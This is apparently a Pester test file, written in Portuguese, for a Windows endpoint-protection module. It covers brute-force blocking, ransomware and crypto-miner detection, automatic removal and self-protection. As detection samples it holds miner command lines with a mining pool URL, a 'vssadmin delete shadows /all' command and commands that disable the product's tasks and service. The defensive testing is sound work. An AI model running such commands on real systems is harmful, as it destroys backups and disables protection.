            ConvertTo-MDCleanIp '\\PC01' | Should -BeNullOrEmpty
            ConvertTo-MDCleanIp '1' | Should -BeNullOrEmpty
            ConvertTo-MDCleanIp '[2001:db8::5]' | Should -Be '2001:db8::5'
        }
    }
}

Describe 'Sentinela: força bruta em tempo real' {
    It 'rajada: 2 falhas em 3 s decide bloquear; falhas espaçadas não' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy
            $st = New-MDBruteForceState
            $t = Get-Date
            $f1 = [pscustomobject]@{ Ip = '203.0.113.20'; Usuario = 'adm'; Quando = $t; Fonte = 'RDP (140)' }
            $f2 = [pscustomobject]@{ Ip = '203.0.113.20'; Usuario = 'adm'; Quando = $t.AddSeconds(1); Fonte = 'RDP (140)' }
            Test-MDLoginFailure -Estado $st -Falha $f1 -Policy $pol | Should -BeNullOrEmpty
            $d = Test-MDLoginFailure -Estado $st -Falha $f2 -Policy $pol
            $d.Ip | Should -Be '203.0.113.20'
            $d.Motivo | Should -BeLike '*2 falhas*3 s*RDP*'
            $g1 = [pscustomobject]@{ Ip = '203.0.113.21'; Usuario = ''; Quando = $t; Fonte = 'SMB (551)' }
            $g2 = [pscustomobject]@{ Ip = '203.0.113.21'; Usuario = ''; Quando = $t.AddSeconds(30); Fonte = 'SMB (551)' }
            Test-MDLoginFailure -Estado $st -Falha $g1 -Policy $pol | Should -BeNullOrEmpty
            Test-MDLoginFailure -Estado $st -Falha $g2 -Policy $pol | Should -BeNullOrEmpty
        }
    }
    It 'a mesma tentativa em dois logs não conta em dobro' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy
            $st = New-MDBruteForceState
            $t = Get-Date
            $a = [pscustomobject]@{ Ip = '203.0.113.22'; Usuario = 'x'; Quando = $t; Fonte = 'Logon do Windows (4625)' }
            $b = [pscustomobject]@{ Ip = '203.0.113.22'; Usuario = ''; Quando = $t; Fonte = 'RDP (140)' }
            Test-MDLoginFailure -Estado $st -Falha $a -Policy $pol | Should -BeNullOrEmpty
            Test-MDLoginFailure -Estado $st -Falha $b -Policy $pol | Should -BeNullOrEmpty
        }
    }
    It 'bloqueia fora da rede liberada, respeita a rede liberada e a pausa' {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Write-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-EventLog { }
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy
            $pol.Allowlist = @('192.168.0.0/24', '127.0.0.1/32')
            $st = New-MDBruteForceState
            $c = @{ IpsBloqueados = 0 }
            Invoke-MDSentinelBlock -Decisao ([pscustomobject]@{ Ip = '203.0.113.30'; Fonte = 'RDP (140)'; Motivo = 'teste' }) -Policy $pol -Estado $st -Contadores $c
            Invoke-MDSentinelBlock -Decisao ([pscustomobject]@{ Ip = '192.168.0.50'; Fonte = 'RDP (140)'; Motivo = 'teste' }) -Policy $pol -Estado $st -Contadores $c
            $c.IpsBloqueados | Should -Be 1
            @(Get-MDAction -Status Ativa | Where-Object Tipo -eq 'BloqueioIP').Count | Should -Be 1
            $pol.BloqueioPausado = $true
            Invoke-MDSentinelBlock -Decisao ([pscustomobject]@{ Ip = '203.0.113.31'; Fonte = 'RDP (140)'; Motivo = 'teste' }) -Policy $pol -Estado $st -Contadores $c
            $c.IpsBloqueados | Should -Be 1
        }
    }
}

Describe 'Sentinela: criptografia em massa' {
    It 'reconhece conteúdo cifrado pelo cabeçalho e pela entropia' {
        InModuleScope MaisDetect.Protect {
            $rng = New-Object System.Security.Cryptography.RNGCryptoServiceProvider
            $aleatorio = New-Object byte[] 4096
            $rng.GetBytes($aleatorio)
            $docx = [byte[]]$aleatorio.Clone(); $docx[0] = 0x50; $docx[1] = 0x4B
            Test-MDEncryptedBytes -Bytes $docx -Extensao '.docx' | Should -BeFalse
            Test-MDEncryptedBytes -Bytes $aleatorio -Extensao '.docx' | Should -BeTrue
            Test-MDEncryptedBytes -Bytes $aleatorio -Extensao '.txt' | Should -BeTrue
            $texto = [Text.Encoding]::UTF8.GetBytes(('Relatório mensal de vendas, linha de texto comum. ' * 80))
            Test-MDEncryptedBytes -Bytes $texto -Extensao '.txt' | Should -BeFalse
            $zeros = New-Object byte[] 4096
            Test-MDEncryptedBytes -Bytes $zeros -Extensao '.xlsx' | Should -BeFalse   # sem assinatura mas sem ruído: não é cifrado
            Test-MDEncryptedBytes -Bytes $aleatorio -Extensao '.exe' | Should -BeNullOrEmpty
        }
    }
    It 'decide responder com 6 arquivos cifrados em 60 s e só alertar com bilhetes de resgate sozinhos' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy
            $st = New-MDRansomwareState
            $agora = Get-Date
            Get-MDRansomwareDecision -Estado $st -Policy $pol | Should -BeNullOrEmpty
            foreach ($i in 1..3) { Add-MDRansomwareIndicator -Lista $st.Notas -Chave "c:\users\x\pasta$i" -Quando $agora }
            $d = Get-MDRansomwareDecision -Estado $st -Policy $pol
            $d.Responder | Should -BeFalse
            foreach ($i in 1..6) { Add-MDRansomwareIndicator -Lista $st.Cifrados -Chave "c:\users\x\doc$i.docx" -Quando $agora }
            $d = Get-MDRansomwareDecision -Estado $st -Policy $pol
            $d.Responder | Should -BeTrue
            $d.Motivo | Should -BeLike '*6 arquivo(s)*'
        }
    }
    It 'renomear para extensão nova agenda a conferência; para .tmp ou .bak não' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy
            $st = New-MDRansomwareState
            $tk = (Get-Date).Ticks.ToString()
            Read-MDFileEvent -Evento @('Renamed', 'C:\Users\x\Documents\a.docx.lockbit', 'C:\Users\x\Documents\a.docx', $tk) -Estado $st -Policy $pol -Iscas @() | Out-Null
            Read-MDFileEvent -Evento @('Renamed', 'C:\Users\x\Documents\b.docx.bak', 'C:\Users\x\Documents\b.docx', $tk) -Estado $st -Policy $pol -Iscas @() | Out-Null
            $st.ExtNovas.Count | Should -Be 1
            $st.Pendentes[0].Extensao | Should -Be '.docx'
            Read-MDFileEvent -Evento @('Created', 'C:\Users\x\Documents\HOW_TO_DECRYPT.txt', '', $tk) -Estado $st -Policy $pol -Iscas @() | Out-Null
            $st.Notas.Count | Should -Be 1
        }
    }
    It 'arquivo-isca mexido pede resposta imediata' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy
            $st = New-MDRansomwareState
            $isca = 'c:\users\x\documents\!maisdetect-nao-apagar.docx'
            $tk = (Get-Date).Ticks.ToString()
            $m = Read-MDFileEvent -Evento @('Changed', 'C:\Users\x\Documents\!MaisDetect-nao-apagar.docx', '', $tk) -Estado $st -Policy $pol -Iscas @($isca)
            $m | Should -BeLike '*isca*'
        }
    }
}

Describe 'Mineração' {
    It 'reconhece minerador pelo nome e pela linha de comando' {
        InModuleScope MaisDetect.Protect {
            Test-MDMinerCommand -Nome 'xmrig.exe' -Linha '' | Should -BeLike '*xmrig*'
            Test-MDMinerCommand -Nome 'svc.exe' -Linha 'svc.exe -o stratum+tcp://pool.supportxmr.com:3333 -u 4AbC' | Should -BeLike '*stratum+tcp://*'
            Test-MDMinerCommand -Nome 'svc.exe' -Linha 'svc.exe --donate-level 1 -a rx/0' | Should -Not -BeNullOrEmpty
            Test-MDMinerCommand -Nome 'chrome.exe' -Linha 'chrome.exe --type=renderer' | Should -BeNullOrEmpty
            Test-MDMinerCommand -Nome 'notepad.exe' -Linha 'notepad.exe C:\docs\miner.txt' | Should -BeNullOrEmpty
        }
    }
    It 'lê o evento 4688' {
        InModuleScope MaisDetect.Protect {
            $x = [xml]'<Event><EventData><Data Name="NewProcessId">0x1f4</Data><Data Name="NewProcessName">C:\Users\x\AppData\Local\Temp\xmrig.exe</Data><Data Name="CommandLine">xmrig.exe -o pool:3333</Data><Data Name="SubjectDomainName">D</Data><Data Name="SubjectUserName">u</Data><Data Name="ParentProcessName">C:\Windows\explorer.exe</Data></EventData></Event>'
            $p = ConvertFrom-MDProcessEvent -Xml $x
            $p.Pid | Should -Be 500
            $p.Nome | Should -Be 'xmrig.exe'
        }
    }
    It 'sinal fraco só alerta uma vez e não suspende' {
        InModuleScope MaisDetect.Protect {
            Mock Write-MDAlert { }
            Mock Suspend-MDProcess { }
            $pol = Get-MDDefaultPolicy
            $st = New-MDMiningState
            $d = [pscustomobject]@{ Pid = 1234; Nome = 'x.exe'; Caminho = 'C:\Users\x\AppData\x.exe'; Motivo = 'CPU alta'; Forte = $false; Ips = @(); Cpu = 90 }
            Invoke-MDMiningResponse -Deteccao $d -Policy $pol -Estado $st -Confirm:$false | Should -BeTrue
            Invoke-MDMiningResponse -Deteccao $d -Policy $pol -Estado $st -Confirm:$false | Should -BeFalse
            Should -Invoke Write-MDAlert -Times 1 -Exactly
            Should -Invoke Suspend-MDProcess -Times 0 -Exactly
        }
    }
    It 'política sem o bloco Mineracao recebe o padrão' {
        InModuleScope MaisDetect.Protect {
            $tmp = Join-Path ([IO.Path]::GetTempPath()) "md-pol-$(New-MDId).json"
            '{"ClientId":"teste"}' | Set-Content -LiteralPath $tmp -Encoding UTF8
            try { (Import-MDPolicy -Path $tmp).Mineracao.Ativo | Should -BeTrue } finally { Remove-Item $tmp -ErrorAction SilentlyContinue }
        }
    }
}

Describe 'Nomes de arquivos de ransomware' {
    It 'reconhece famílias conhecidas pelo nome e ignora arquivos comuns' {
        InModuleScope MaisDetect.Protect {
            foreach ($n in 'contrato.docx.akira', 'nota.pdf.lockbit', 'x.xlsx.PLAY', 'foto.jpg.medusa', 'a.docx.id-1A2B3C4D.[fulano@mail.com].xyzw', 'b.xlsx.[ajuda@proton.me].qpk') { Test-MDRansomFileName -Nome $n | Should -BeTrue -Because $n }
            foreach ($n in 'contrato.docx', 'backup.sql.zip', 'notas.txt.bak', 'pagina.html.css', 'config.json.old', 'relatorio.v2.docx', 'a.akira', 'planilha.xlsx.axx', 'carta.docx.enc', 'foto.jpg.bin', 'email fulano@mail.com.pdf', 'dados.csv.backup') { Test-MDRansomFileName -Nome $n | Should -BeFalse -Because $n }
            Test-MDRansomFileName -Nome 'carta.docx.locked' -Generica | Should -BeTrue
            $script:MDRansomExt.Count | Should -BeGreaterThan 700
            foreach ($e in '.zip', '.exe', '.dll', '.docx', '.pdf', '.txt', '.bak', '.java', '.css', '.mp3', '.bin', '.rmd', '.cnc') { $script:MDRansomExt.Contains($e) | Should -BeFalse -Because $e }
            foreach ($n in 'akira_readme.txt', 'README-RECOVER-abc123.txt', '!!!READ_ME_MEDUSA!!!.txt', 'README-GENTLEMEN.txt', 'Restore-My-Files.txt', 'HOW_TO_DECRYPT.txt') { $n -match $script:MDRansomNoteKnown | Should -BeTrue -Because $n }
            foreach ($n in 'README.txt', 'readme.md', 'leia-me.txt', 'instrucoes.txt') { $n -match $script:MDRansomNoteKnown | Should -BeFalse -Because $n }
        }
    }
    It '3 arquivos renomeados para extensão conhecida pedem resposta; 2 não' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy; $st = New-MDRansomwareState; $tk = (Get-Date).Ticks.ToString()
            foreach ($i in 1..2) { Read-MDFileEvent -Evento @('Renamed', "C:\d\a$i.docx.akira", "C:\d\a$i.docx", $tk) -Estado $st -Policy $pol -Iscas @() | Out-Null }
            Get-MDRansomwareDecision -Estado $st -Policy $pol | Should -BeNullOrEmpty
            Read-MDFileEvent -Evento @('Renamed', 'C:\d\a3.docx.akira', 'C:\d\a3.docx', $tk) -Estado $st -Policy $pol -Iscas @() | Out-Null
            (Get-MDRansomwareDecision -Estado $st -Policy $pol).Responder | Should -BeTrue
        }
    }
    It 'varredura acha arquivos já cifrados e não apaga nada' {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        $d = Join-Path $TestDrive 'dados'; New-Item -ItemType Directory "$d/sub" -Force | Out-Null
        foreach ($n in 'a.docx.akira', 'b.docx', 'sub/c.pdf.lockbit', 'sub/akira_readme.txt') { Set-Content "$d/$n" 'x' }
        $r = Invoke-MDEncryptedFileScan -Pastas $d -Forcar
        $r.Total | Should -Be 2
        @($r.Bilhetes).Count | Should -Be 1
        @(Get-ChildItem $d -Recurse -File).Count | Should -Be 4
    }
}

Describe 'Remoção automática' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        $script:dir = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $script:dir | Out-Null
        Mock -ModuleName MaisDetect.Protect Write-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-MDPersistItem { }
        Mock -ModuleName MaisDetect.Protect Get-CimInstance { }
        Mock -ModuleName MaisDetect.Protect Suspend-MDProcess { }
        Mock -ModuleName MaisDetect.Protect Get-MDFileSignature { 'Invalida' }
        Mock -ModuleName MaisDetect.Protect Test-MDUserWritablePath { $true }
    }
    It 'minerador conhecido: fecha, exclui, guarda cópia embaralhada e restaura' {
        $exe = Join-Path $script:dir 'xmrig.exe'
        [IO.File]::WriteAllBytes($exe, [byte[]](77, 90) + [byte[]](1..200))
        $antes = (Get-FileHash $exe).Hash
        $d = [pscustomobject]@{ Pid = 0; Nome = 'xmrig.exe'; Caminho = $exe; Motivo = 'teste'; Forte = $true; Ips = @(); Cpu = 90; Prova = 'Nome' }
        Invoke-MDMiningResponse -Deteccao $d -Confirm:$false | Should -BeTrue
        Test-Path $exe | Should -BeFalse
        $q = @(Get-MDAction | Where-Object Tipo -eq 'Quarentena')
        $q.Count | Should -Be 1
        [IO.File]::ReadAllBytes($q[0].Desfazer.Copia)[0] | Should -Not -Be 77
        @((Get-MDRemovalStatus).Itens).Count | Should -Be 1
        Undo-MDAction -ClientId padrao -Todas -Confirm:$false -WarningAction SilentlyContinue
        Test-Path $exe | Should -BeFalse -Because 'desfazer tudo não devolve programa malicioso'
        Undo-MDAction -Id $q[0].Id -Confirm:$false
        (Get-FileHash $exe).Hash | Should -Be $antes
        Invoke-MDMiningResponse -Deteccao $d -Confirm:$false | Out-Null
        Test-Path $exe | Should -BeTrue -Because 'restaurado pelo administrador não é removido de novo'
    }
    It 'GuardarCopiaDias 0 apaga de vez, e cópia vencida some' {
        $exe = Join-Path $script:dir 'xmrig.exe'; Set-Content $exe 'x'
        $pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        $pol.Remocao.GuardarCopiaDias = 0
        Invoke-MDThreatRemoval -Nome 'xmrig.exe' -Caminho $exe -Tipo Mineracao -Motivo t -Policy $pol -Confirm:$false | Out-Null
        Test-Path $exe | Should -BeFalse
        @(Get-MDAction).Count | Should -Be 0
        Set-Content $exe 'x'
        $pol.Remocao.GuardarCopiaDias = 30
        Invoke-MDThreatRemoval -Nome 'xmrig.exe' -Caminho $exe -Tipo Mineracao -Motivo t -Policy $pol -Confirm:$false | Out-Null
        $c = (Get-MDAction)[0].Desfazer.Copia
        InModuleScope MaisDetect.Protect { $j = @(Read-MDJournal); $j[0].ExpiraEm = (Get-Date).AddDays(-1).ToString('o'); Write-MDJournal $j }
        Remove-MDExpiredQuarantine
        Test-Path $c | Should -BeFalse
        @(Get-MDAction).Count | Should -Be 0
    }
    It 'fecha processo de verdade e remove serviço, tarefa e inicialização ligados ao arquivo' {
        $exe = Join-Path $script:dir 'xmrig'
        Copy-Item /bin/sleep $exe; & chmod +x $exe
        $p = Start-Process $exe -ArgumentList 100 -PassThru
        Mock -ModuleName MaisDetect.Protect Get-MDPersistItem {
            InModuleScope MaisDetect.Protect -Parameters @{ e = $exe } { param($e)
                New-MDPersistItem -Tipo 'Tarefa' -Nome 'ruim' -Comando "`"$e`" 1" -Local '\'
                New-MDPersistItem -Tipo 'Servico' -Nome 'bom' -Comando 'C:\Windows\System32\svchost.exe -k x'
            }
        }
        Mock -ModuleName MaisDetect.Protect Remove-MDPersistItem { @{ Tipo = $Item.Tipo; Nome = $Item.Nome } }
        $r = Invoke-MDThreatRemoval -ProcessId $p.Id -Nome 'xmrig' -Caminho $exe -Tipo Mineracao -Motivo t -Confirm:$false
        $p.HasExited | Should -BeTrue
        Test-Path $exe | Should -BeFalse
        Should -Invoke -ModuleName MaisDetect.Protect Remove-MDPersistItem -Times 1 -Exactly -ParameterFilter { $Item.Nome -eq 'ruim' }
        $r.Texto | Should -BeLike '*programa fechado*ruim*arquivo excluído*'
    }
    It 'nunca exclui interpretador, programa assinado, instalado há tempo, liberado ou com remoção desligada' {
        $pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        $f = { param($n) $x = Join-Path $script:dir $n; Set-Content $x 'x'; $x }
        (Get-MDRemovalDecision -Caminho (& $f 'python.exe') -Prova Linha -Policy $pol).Remover | Should -BeFalse
        $a = & $f 'app.exe'
        (Get-MDRemovalDecision -Caminho $a -Prova Cifra -Policy $pol).Remover | Should -BeTrue
        Mock -ModuleName MaisDetect.Protect Get-MDFileSignature { 'Valida' }
        (Get-MDRemovalDecision -Caminho $a -Prova Cifra -Policy $pol).Remover | Should -BeFalse
        Mock -ModuleName MaisDetect.Protect Get-MDFileSignature { 'Invalida' }
        Mock -ModuleName MaisDetect.Protect Test-MDUserWritablePath { $false }
        (Get-MDRemovalDecision -Caminho $a -Prova Cifra -Policy $pol -Inicio (Get-Date).AddDays(-3)).Remover | Should -BeFalse
        (Get-MDRemovalDecision -Caminho $a -Prova Cifra -Policy $pol -Inicio (Get-Date)).Remover | Should -BeTrue
        (Get-MDRemovalDecision -Caminho $a -Prova Rede -Policy $pol).Remover | Should -BeFalse
        $x = & $f 'xmrig.exe'
        $pol.Mineracao.ProcessosPermitidos = @('xmrig.exe')
        (Get-MDRemovalDecision -Caminho $x -Prova Nome -Policy $pol).Remover | Should -BeFalse
        $pol.Mineracao.ProcessosPermitidos = @(); $pol.Remocao.Ativo = $false
        (Get-MDRemovalDecision -Caminho $x -Prova Nome -Policy $pol).Remover | Should -BeFalse
    }
    It 'ransomware: criptografia confirmada exclui o programa; sinal fraco só suspende' {
        $exe = Join-Path $script:dir 'locker.exe'; Set-Content $exe 'x'
        Mock -ModuleName MaisDetect.Protect Get-MDTopWriterProcess { [pscustomobject]@{ ProcessId = 999999; Nome = 'locker.exe'; BytesGravados = 9MB; Caminho = $exe; Inicio = (Get-Date) } }
        Invoke-MDRansomwareResponse -Motivo 'isca' -Confirm:$false
        Test-Path $exe | Should -BeTrue
        Invoke-MDRansomwareResponse -Motivo 'cifra' -Evidencia Cifra -Confirm:$false
        Test-Path $exe | Should -BeFalse
        Should -Invoke -ModuleName MaisDetect.Protect Suspend-MDProcess -Times 2 -Exactly
    }
    It 'apagar todas as cópias de sombra é prova; apagar uma só (backup) não' {
        InModuleScope MaisDetect.Protect {
            $m = { param($c) [xml]"<Event><EventData><Data Name='NewProcessName'>vssadmin.exe</Data><Data Name='CommandLine'>$c</Data><Data Name='ParentProcessName'>C:\x.exe</Data></EventData></Event>" }
            (Test-MDShadowDeleteEvent -Xml (& $m 'vssadmin delete shadows /all /quiet')).Evidencia | Should -Be 'Sombra'
            (Test-MDShadowDeleteEvent -Xml (& $m 'vssadmin delete shadows /for=C: /oldest')).Evidencia | Should -Be 'Fraca'
            (Test-MDShadowDeleteEvent -Xml (& $m 'vssadmin delete shadows /shadow={ab-12} /quiet')).Evidencia | Should -Be 'Fraca'
        }
    }
    It 'minerador com nome trocado é reconhecido pelo conteúdo' {
        $a = Join-Path $script:dir 'a.exe'; $b = Join-Path $script:dir 'b.exe'
        Set-Content $a (('x' * 2000) + ' stratum+tcp:// --donate-level XMRig 6.2 RandomX')
        Set-Content $b (('x' * 2000) + ' bloqueia xmrig')
        InModuleScope MaisDetect.Protect -Parameters @{ a = $a; b = $b } { param($a, $b)
            Test-MDMinerFile $a | Should -Not -BeNullOrEmpty
            Test-MDMinerFile $b | Should -BeNullOrEmpty
        }
    }
    It 'pasta do Windows é protegida, menos onde se esconde programa; linha de comando vira caminho' {
        InModuleScope MaisDetect.Protect {
            $env:windir = 'C:\Windows'
            try {
                Test-MDSystemPath 'C:\Windows\System32\svchost.exe' | Should -BeTrue
                Test-MDSystemPath 'C:\Windows\Fonts\taskhostw.exe' | Should -BeFalse
                Test-MDSystemPath 'C:\Users\x\svchost.exe' | Should -BeFalse
                Test-MDSystemPath 'C:\WindowsFalso\a.exe' | Should -BeFalse
                Get-MDExeFromCommand '"C:\Program Files\a b\x.exe" -k y' | Should -Be 'C:\Program Files\a b\x.exe'
                Get-MDExeFromCommand 'C:\Program Files\a b\x.exe -k y' | Should -Be 'C:\Program Files\a b\x.exe'
            } finally { $env:windir = $null }
        }
    }
    It 'navegador com endereço de pool só alerta; powershell minerando é fechado sem excluir o arquivo' {
        Mock -ModuleName MaisDetect.Protect Invoke-MDThreatRemoval { [pscustomobject]@{ Fez = $true; Texto = 'programa fechado'; Id = '' } }
        $ch = Join-Path $script:dir 'chrome.exe'; $ps = Join-Path $script:dir 'powershell.exe'; Set-Content $ch x; Set-Content $ps x
        $d = [pscustomobject]@{ Pid = 0; Nome = 'chrome.exe'; Caminho = $ch; Motivo = 'm'; Forte = $true; Ips = @(); Cpu = 1; Prova = 'Linha' }
        Invoke-MDMiningResponse -Deteccao $d -Confirm:$false | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect Invoke-MDThreatRemoval -Times 0 -Exactly
        $d.Nome = 'powershell.exe'; $d.Caminho = $ps
        Invoke-MDMiningResponse -Deteccao $d -Confirm:$false | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect Invoke-MDThreatRemoval -Times 1 -Exactly -ParameterFilter { $SoFechar }
    }
    It 'YARA da aba Limpeza só é liberado pelo arquivo exato; arquivos isolados não disparam a Sentinela' {
        $falso = Join-Path $script:dir 'yara64.exe'; Set-Content $falso 'xmrig'
        InModuleScope MaisDetect.Protect -Parameters @{ falso = $falso; dir = $script:dir } { param($falso, $dir)
            Test-MDLimpezaYara 'yara64' $falso | Should -BeFalse
            Test-MDLimpezaYara 'yara64' '' | Should -BeFalse
            Test-MDLimpezaYara 'xmrig' $falso | Should -BeFalse
            $script:MDLimpezaYara.Count | Should -Be 2
            'D:\_LimpaMaquina\2026\a.docx' -match $script:MDSentinelIgnore | Should -BeTrue
            'D:\Dados\a.docx' -match $script:MDSentinelIgnore | Should -BeFalse
        }
        $real = Join-Path $PSScriptRoot '../../mais-detect/limpeza/bin/yara64.exe'
        if (Test-Path $real) { InModuleScope MaisDetect.Protect -Parameters @{ r = $real } { param($r) Test-MDLimpezaYara 'yara64' $r | Should -BeTrue } }
    }
    It 'reinstalar mantém a configuração de remoção' {
        InModuleScope MaisDetect.Protect {
            $tmp = Join-Path ([IO.Path]::GetTempPath()) "md-$(New-MDId).json"
            '{"ClientId":"t","Remocao":{"GuardarCopiaDias":7}}' | Set-Content $tmp
            try { $p = Import-MDPolicy -Path $tmp; $p.Remocao.GuardarCopiaDias | Should -Be 7; $p.Remocao.Ativo | Should -BeTrue } finally { Remove-Item $tmp }
        }
    }
}

Describe 'Autoproteção' {
    It 'reconhece comando contra o Mais Detect' {
        Test-MDTamperCommand 'schtasks.exe' 'schtasks /delete /tn "\MaisDetect\Protecao sentinela" /f' | Should -Not -BeNullOrEmpty
        Test-MDTamperCommand 'bcdedit.exe' 'bcdedit /set {default} safeboot network' | Should -Not -BeNullOrEmpty
    }
    It 'ignora consulta e os comandos do próprio Mais Detect' {
        Test-MDTamperCommand 'schtasks.exe' 'schtasks /query /tn "Mais Detect"' | Should -BeNullOrEmpty
        InModuleScope MaisDetect.Protect {
            Test-MDTamperCommand 'powershell.exe' "powershell.exe $(Get-MDGuardArgs)" | Should -BeNullOrEmpty
            Test-MDTamperCommand 'powershell.exe' "powershell.exe $(Get-MDPeriodicArgs)" | Should -BeNullOrEmpty
        }
    }
    It 'remove o programa sem assinatura que mandou desligar e avisa' {
        InModuleScope MaisDetect.Protect {
            Mock Get-CimInstance { }
            Mock Get-MDProcessChain { [pscustomobject]@{ Pid = 4321; Nome = 'mal.exe'; Caminho = 'C:\Users\ana\mal.exe'; Inicio = $null } }
            Mock Get-MDRemovalDecision { [pscustomobject]@{ Remover = ($Prova -eq 'Sabotagem'); Motivo = 't' } }
            Mock Invoke-MDThreatRemoval { [pscustomobject]@{ Fez = $true; Texto = 'ok'; Id = 'x' } }
            Mock Write-MDAlert { }
            $xml = [xml]'<Event><EventData><Data Name="NewProcessId">0x99</Data><Data Name="NewProcessName">C:\Windows\System32\sc.exe</Data><Data Name="ProcessId">0x10e1</Data><Data Name="CommandLine">sc stop MaisDetectReserva</Data></EventData></Event>'
            Invoke-MDTamperResponse -Xml $xml -Processo (ConvertFrom-MDProcessEvent -Xml $xml) -Policy (Get-MDDefaultPolicy) | Should -Not -BeNullOrEmpty
            Should -Invoke Invoke-MDThreatRemoval -Times 1
            Should -Invoke Write-MDAlert -Times 2
        }
    }
    It 'nome de arquivo trocado não conta como cifrado' {
        InModuleScope MaisDetect.Protect {
            $b = New-Object byte[] 4096; (New-Object Random 7).NextBytes($b)
            Test-MDEncryptedBytes -Bytes $b -Extensao '.jpg' | Should -BeTrue
            $b[0] = 0x89; $b[1] = 0x50; $b[2] = 0x4E; $b[3] = 0x47
            Test-MDEncryptedBytes -Bytes $b -Extensao '.jpg' | Should -BeFalse
        }
    }
}

Describe 'Nome no Gerenciador de Tarefas' {
        BeforeEach { InModuleScope MaisDetect.Protect {
            $script:pfAntes = $env:ProgramFiles; $env:ProgramFiles = Join-Path ([IO.Path]::GetTempPath()) ([Guid]::NewGuid().ToString('N'))
            [void][IO.Directory]::CreateDirectory((Get-MDProgramFolder)); [void][IO.Directory]::CreateDirectory((Get-MDGuardFolder))
            foreach ($n in $script:MDProgramas) { [IO.File]::WriteAllText((Join-Path (Get-MDProgramFolder) "$n.exe"), 'x') }
            foreach ($a in 'sem-programa.txt', 'falhas-programa.txt') { [IO.File]::Delete((Join-Path (Get-MDGuardFolder) $a)) }
        } }
        AfterEach { InModuleScope MaisDetect.Protect { foreach ($a in 'sem-programa.txt', 'falhas-programa.txt') { [IO.File]::Delete((Join-Path (Get-MDGuardFolder) $a)) }; $env:ProgramFiles = $script:pfAntes } }
        It 'motor e Sentinela usam o programa próprio; o resto segue no powershell.exe' { InModuleScope MaisDetect.Protect {
            Get-MDTaskProgram 'Mais Detect' | Should -BeLike '*MaisDetect.exe'
            Get-MDTaskProgram $script:MDSentinelTask | Should -BeLike '*MaisDetect-Protecao.exe'
            Get-MDTaskProgram 'Protecao forca bruta' | Should -Be 'powershell.exe'
        } }
        It 'programa apagado ou barrado volta para o powershell.exe' { InModuleScope MaisDetect.Protect {
            [IO.File]::Delete((Join-Path (Get-MDProgramFolder) 'MaisDetect.exe'))
            Get-MDTaskProgram 'Mais Detect' | Should -Be 'powershell.exe'
            Test-MDProgram | Should -Be $false
            Get-MDTaskProgram $script:MDSentinelTask | Should -Be 'powershell.exe'
        } }
        It 'três quedas em 1 hora desistem do programa' { InModuleScope MaisDetect.Protect {
            Mock Test-MDProgram { $true }
            Add-MDProgramFail 'Mais Detect'; Add-MDProgramFail 'Mais Detect'; Get-MDTaskProgram 'Mais Detect' | Should -BeLike '*MaisDetect.exe'
            Add-MDProgramFail 'Mais Detect'; Get-MDTaskProgram 'Mais Detect' | Should -Be 'powershell.exe'
        } }
        It 'só o caminho instalado vale como programa próprio' { InModuleScope MaisDetect.Protect {
            Test-MDOwnProgram (Join-Path (Get-MDProgramFolder) 'MaisDetect.exe') | Should -Be $true
            Test-MDOwnProgram 'C:\Temp\MaisDetect.exe' | Should -Be $false
            Test-MDOwnProgram '' | Should -Be $false
        } }
}

Describe 'Vigia do motor' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        InModuleScope MaisDetect.Protect {
            $script:MDPainelSemResposta = 0; $script:MDPainelReligado = @(); $script:MDPainelAvisado = [datetime]::MinValue; $script:MDPainelVivoEm = [datetime]::MinValue
            Mock Read-MDGuardState { @{ Ativa = $true; Servico = $true; Tarefas = @([pscustomobject]@{ Nome = 'Mais Detect' }); Arquivos = @() } }
            Mock Restart-MDPanel { }
            Mock Write-MDAlert { }
            Mock Get-MDPanelProcess { }
            Mock Start-Sleep { }
        }
    }
    It 'distingue parado, travado, outro programa e vivo' {
        InModuleScope MaisDetect.Protect {
            $s = New-Object Net.Sockets.TcpListener([Net.IPAddress]::Loopback, 0); $s.Start(); $porta = $s.LocalEndpoint.Port
            Get-MDPanelState $porta 700 | Should -Be 'Travado'
            $s.Stop()
            Get-MDPanelState $porta 700 | Should -Be 'Parado'
            foreach ($c in @(@('X-MaisDetect-Versao: 1', '{"Laco":2}', 'Vivo'), @('X-MaisDetect-Versao: 1', '{"Laco":4000}', 'Travado'), @('X-Nada: 1', 'oi', 'Outro'))) {
                $s = New-Object Net.Sockets.TcpListener([Net.IPAddress]::Loopback, 0); $s.Start()
                $ps = [powershell]::Create(); [void]$ps.AddScript({ param($s, $cab, $corpo)
                    $k = $s.AcceptTcpClient(); $n = $k.GetStream(); $b = New-Object byte[] 4096; [void]$n.Read($b, 0, 4096)
                    $r = [Text.Encoding]::ASCII.GetBytes("HTTP/1.1 200 OK`r`n$cab`r`nContent-Length: $($corpo.Length)`r`nConnection: close`r`n`r`n$corpo"); $n.Write($r, 0, $r.Length); $k.Close() }).AddArgument($s).AddArgument($c[0]).AddArgument($c[1])
